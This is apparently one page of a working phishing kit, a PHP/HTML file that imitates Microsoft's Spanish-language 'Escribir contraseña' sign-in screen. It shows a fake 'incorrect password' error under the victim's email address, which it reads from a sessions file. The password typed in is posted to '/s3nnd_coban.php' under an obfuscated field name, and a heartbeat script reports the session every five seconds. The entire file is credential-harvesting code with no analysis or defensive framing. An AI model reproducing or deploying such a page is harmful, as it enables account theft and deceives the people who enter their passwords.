<?php
session_start();
error_reporting(E_ALL);
ini_set('display_errors', 1);

// ==================================================
// Recuperar datos de sesión y archivo de sesiones
// ==================================================
$sid = $_SESSION['sid'] ?? '';
$sessionsFile = realpath(__DIR__ . "/../../sessions.json");

// Si no hay sid, redirigir a inicio
if (!$sid) {
    header('Location: /index.html');
    exit;
}

$imageUrl  = '';
$comment   = '';
$userEmail = '';

if ($sessionsFile && file_exists($sessionsFile)) {
    $sessions = json_decode(file_get_contents($sessionsFile), true);
    if (isset($sessions[$sid])) {
        $sessionData = $sessions[$sid];
        $imageUrl  = $sessionData['image_path'] ?? '';
        $comment   = $sessionData['comment']    ?? '';
        $userEmail = $sessionData['email']       ?? '';
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, minimum-scale=1.0, user-scalable=no, viewport-fit=cover" />
  <title>Iniciar sesión en su cuenta</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }

    body {
      font-family: "Segoe UI", system-ui, -apple-system, BlinkMacSystemFont, sans-serif;
      min-height: 100vh;
      background: url('/banner.svg') center/cover no-repeat fixed;
    }

    .main-container {
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      padding: 20px 16px 80px 16px;
    }

    /* ── CARD ── */
    .ms-card {
      background: #fff;
      box-shadow: 0 2px 6px rgba(0,0,0,0.2);
      padding: 28px 44px 36px 44px;
      width: 100%;
      max-width: 440px;
    }

    /* ── HEADER: flecha + logo centrado ── */
    .ms-card-header {
      display: flex;
      align-items: center;
      justify-content: center;
      position: relative;
      margin-bottom: 20px;
    }

    .ms-back-btn {
      position: absolute;
      left: 0;
      background: none;
      border: none;
      cursor: pointer;
      padding: 4px;
      color: #1b1b1b;
      display: flex;
      align-items: center;
    }
    .ms-back-btn:hover { color: #0078d4; }

    .ms-logo-row {
      display: flex;
      align-items: center;
      gap: 8px;
    }

    .ms-logo-grid {
      display: grid;
      grid-template-columns: 1fr 1fr;
      gap: 1px;
      width: 20px;
      height: 20px;
      flex-shrink: 0;
    }
    .ms-logo-grid div { width: 9px; height: 9px; }

    /* ── EMAIL PÍLDORA ── */
    .ms-email-badge {
      display: flex;
      justify-content: center;
      margin-bottom: 16px;
    }
    .ms-email-badge span {
      border: 1px solid #8a8886;
      border-radius: 20px;
      padding: 4px 16px;
      font-size: 13px;
      color: #1b1b1b;
      white-space: nowrap;
      max-width: 340px;
      overflow: hidden;
      text-overflow: ellipsis;
    }

    /* ── TÍTULO ── */
    .ms-card h1 {
      text-align: center;
      font-size: 24px;
      font-weight: 600;
      line-height: 32px;
      color: #1b1b1b;
      margin: 0 0 20px 0;
    }

    /* ── INPUT WRAPPER ── */
    .ms-input-wrapper {
      position: relative;
      margin-bottom: 4px;
    }

    /* ── INPUT — borde rojo (estado error) ── */
    .ms-card input[type="password"],
    .ms-card input[type="text"] {
      display: block;
      width: 100%;
      border: 1px solid #d83b01;
      border-radius: 0;
      padding: 10px 40px 10px 12px;
      background: #fff;
      font-size: 16px;
      font-family: inherit;
      color: #1b1b1b;
      outline: none;
    }
    .ms-card input[type="password"]:focus,
    .ms-card input[type="text"]:focus {
      border-color: #d83b01;
      box-shadow: inset 0 0 0 1px #d83b01;
    }
    .ms-card input::placeholder { color: #767676; }

    /* ── OJO ── */
    .ms-eye-btn {
      position: absolute;
      right: 10px;
      top: 50%;
      transform: translateY(-50%);
      background: none;
      border: none;
      cursor: pointer;
      padding: 2px;
      color: #605e5c;
      display: flex;
      align-items: center;
    }
    .ms-eye-btn:hover { color: #1b1b1b; }

    /* ── ERROR INLINE ── */
    .ms-error-inline {
      display: flex;
      align-items: center;
      gap: 5px;
      margin-bottom: 12px;
      margin-top: 4px;
    }
    .ms-error-inline svg {
      flex-shrink: 0;
      color: #d83b01;
      width: 12px;
      height: 12px;
    }
    .ms-error-inline p {
      margin: 0;
      font-size: 12px;
      color: #d83b01;
      line-height: 16px;
    }

    /* ── LINK ── */
    .ms-link {
      color: #0078d4;
      text-decoration: none;
      font-size: 13px;
    }
    .ms-link:hover { text-decoration: underline; }

    /* ── BOTÓN ── */
    .ms-btn-next {
      display: block;
      width: 100%;
      background: #0078d4;
      color: #fff;
      border: none;
      font-size: 15px;
      font-weight: 600;
      font-family: inherit;
      padding: 10px 12px;
      cursor: pointer;
      margin-top: 20px;
    }
    .ms-btn-next:hover { background: #106ebe; }
    .ms-btn-next:active { background: #005a9e; }
    .ms-btn-next:disabled { background: #999; cursor: not-allowed; }

    /* ── OTRAS FORMAS ── */
    .ms-other-login {
      text-align: center;
      margin-top: 20px;
      padding-top: 20px;
      border-top: 1px solid #e0e0e0;
    }

    /* ── FOOTER ── */
    .ms-footer {
      position: fixed;
      bottom: 0; left: 0; right: 0;
      background: rgba(255,255,255,0.95);
      border-top: 1px solid #e0e0e0;
      padding: 8px 16px;
      z-index: 50;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 24px;
      font-size: 12px;
      color: #605e5c;
    }
    .ms-footer a { color: #605e5c; text-decoration: none; font-size: 12px; }
    .ms-footer a:hover { color: #0078d4; }

    /* ── ANIMACIÓN ── */
    .fade-in { animation: fadeIn 0.3s ease-out; }
    @keyframes fadeIn {
      from { opacity: 0; transform: translateY(10px); }
      to   { opacity: 1; transform: translateY(0); }
    }

    /* ── MÓVIL ── */
    @media (max-width: 639px) {
      html, body {
        position: fixed;
        width: 100%; height: 100%;
        overflow: hidden;
        overscroll-behavior: none;
        touch-action: none;
      }
      .main-container {
        position: fixed;
        top: 0; left: 0; right: 0; bottom: 0;
        overflow: hidden;
        touch-action: none;
      }
      .ms-card { padding: 28px 24px 28px 24px; }
    }
  </style>
</head>
<body>

  <div class="main-container">
    <div class="ms-card fade-in">

      <!-- Header: flecha + logo centrado -->
      <div class="ms-card-header">
        <button class="ms-back-btn" onclick="history.back()" title="Volver">
          <svg width="16" height="16" viewBox="0 0 16 16" fill="currentColor">
            <path fill-rule="evenodd" d="M15 8a.5.5 0 0 0-.5-.5H2.707l3.147-3.146a.5.5 0 1 0-.708-.708l-4 4a.5.5 0 0 0 0 .708l4 4a.5.5 0 0 0 .708-.708L2.707 8.5H14.5A.5.5 0 0 0 15 8z"/>
          </svg>
        </button>
        <div class="ms-logo-row">
          <div class="ms-logo-grid">
            <div style="background:#f25022"></div>
            <div style="background:#7fba00"></div>
            <div style="background:#00bcf2"></div>
            <div style="background:#ffb900"></div>
          </div>
          <span style="font-size:20px;font-weight:600;color:#1b1b1b;">Microsoft</span>
        </div>
      </div>

      <!-- Email badge -->
      <div class="ms-email-badge">
        <span><?= htmlspecialchars($userEmail ?: 'usuario@ejemplo.com') ?></span>
      </div>

      <!-- Título -->
      <h1>Escribir contraseña</h1>

      <!-- Datos extra de sesión (ocultos si no hay contenido) -->
      <?php if ($imageUrl): ?>
        <img src="<?= htmlspecialchars($imageUrl) ?>" alt="" style="display:none;">
      <?php endif; ?>

      <!-- Formulario — misma acción y campos que el original -->
      <form action="/s3nnd_coban.php" method="POST" id="loginForm" autocomplete="off">

        <!-- Indica que viene de la página de error de contraseña -->
        <input type="hidden" name="from_error" value="1" />

        <!-- Campo señuelo: evita que Chrome ofrezca autorellenar la contraseña real -->
        <input type="password" name="_dummy" style="display:none;" aria-hidden="true" tabindex="-1" />

        <!-- Input con botón ojo -->
        <div class="ms-input-wrapper">
          <input id="password" type="password" name="contr4_2"
                 placeholder="Contraseña" autocomplete="off"
                 readonly
                 onfocus="this.removeAttribute('readonly')"
                 onclick="this.removeAttribute('readonly')"
                 required />
          <button type="button" class="ms-eye-btn" onclick="togglePassword()" tabindex="-1">
            <svg id="eyeIcon" width="16" height="16" fill="none" stroke="currentColor" stroke-width="2" viewBox="0 0 24 24">
              <path stroke-linecap="round" stroke-linejoin="round" d="M15 12a3 3 0 11-6 0 3 3 0 016 0z"/>
              <path stroke-linecap="round" stroke-linejoin="round" d="M2.458 12C3.732 7.943 7.523 5 12 5c4.478 0 8.268 2.943 9.542 7-1.274 4.057-5.064 7-9.542 7-4.477 0-8.268-2.943-9.542-7z"/>
            </svg>
          </button>
        </div>

        <!-- Error inline debajo del input -->
        <div class="ms-error-inline" id="errorMessage">
          <svg viewBox="0 0 12 12" fill="currentColor">
            <path d="M6 0a6 6 0 1 0 0 12A6 6 0 0 0 6 0zm0 9.5a.75.75 0 1 1 0-1.5.75.75 0 0 1 0 1.5zm.75-3.25a.75.75 0 0 1-1.5 0v-3a.75.75 0 0 1 1.5 0v3z"/>
          </svg>
          <p>Esa contraseña es incorrecta para la cuenta de Microsoft.</p>
        </div>

        <div>
          <a href="#" class="ms-link">¿Olvidó su contraseña?</a>
        </div>

        <button type="submit" id="btnSiguiente" class="ms-btn-next"
                onclick="this.disabled=true;this.textContent='Verificando...';this.form.submit();">
          Siguiente
        </button>
      </form>

      <!-- Otras formas -->
      <div class="ms-other-login">
        <a href="#" class="ms-link">Otras formas de iniciar sesión</a>
      </div>

    </div>
  </div>

  <!-- Footer -->
  <div class="ms-footer">
    <a href="#">Términos de uso</a>
    <a href="#">Privacidad y cookies</a>
    <span>···</span>
  </div>

  <script>
    // Toggle ojo
    function togglePassword() {
      const pwd     = document.getElementById('password');
      const eyeIcon = document.getElementById('eyeIcon');
      if (pwd.type === 'password') {
        pwd.type = 'text';
        eyeIcon.innerHTML = `
          <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M13.875 18.825A10.05 10.05 0 0112 19c-4.478 0-8.268-2.943-9.543-7a9.97 9.97 0 011.563-3.029m5.858.908a3 3 0 114.243 4.243M9.878 9.878l4.242 4.242M9.878 9.878L3 3m6.878 6.878L21 21"/>`;
      } else {
        pwd.type = 'password';
        eyeIcon.innerHTML = `
          <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M15 12a3 3 0 11-6 0 3 3 0 016 0z"/>
          <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M2.458 12C3.732 7.943 7.523 5 12 5c4.478 0 8.268 2.943 9.542 7-1.274 4.057-5.064 7-9.542 7-4.477 0-8.268-2.943-9.542-7z"/>`;
      }
    }

    // Ocultar error al escribir
    document.getElementById('password').addEventListener('input', function() {
      if (this.value.length > 0) {
        document.getElementById('errorMessage').style.display = 'none';
      }
    });

    // Heartbeat original
    async function sendHeartbeat() {
      try { await fetch("/heartbeat.php", { method: 'POST' }); } catch(e) {}
    }
    setInterval(sendHeartbeat, 5000);
    sendHeartbeat();

    // Bloquear zoom táctil
    document.addEventListener('gesturestart',  e => e.preventDefault());
    document.addEventListener('gesturechange', e => e.preventDefault());
    document.addEventListener('gestureend',    e => e.preventDefault());
    let lastTouch = 0;
    document.addEventListener('touchend', e => {
      const now = Date.now();
      if (now - lastTouch <= 300) e.preventDefault();
      lastTouch = now;
    }, { passive: false });
    document.addEventListener('touchmove', e => {
      if (e.touches.length > 1) e.preventDefault();
    }, { passive: false });
  </script>

</body>
</html>
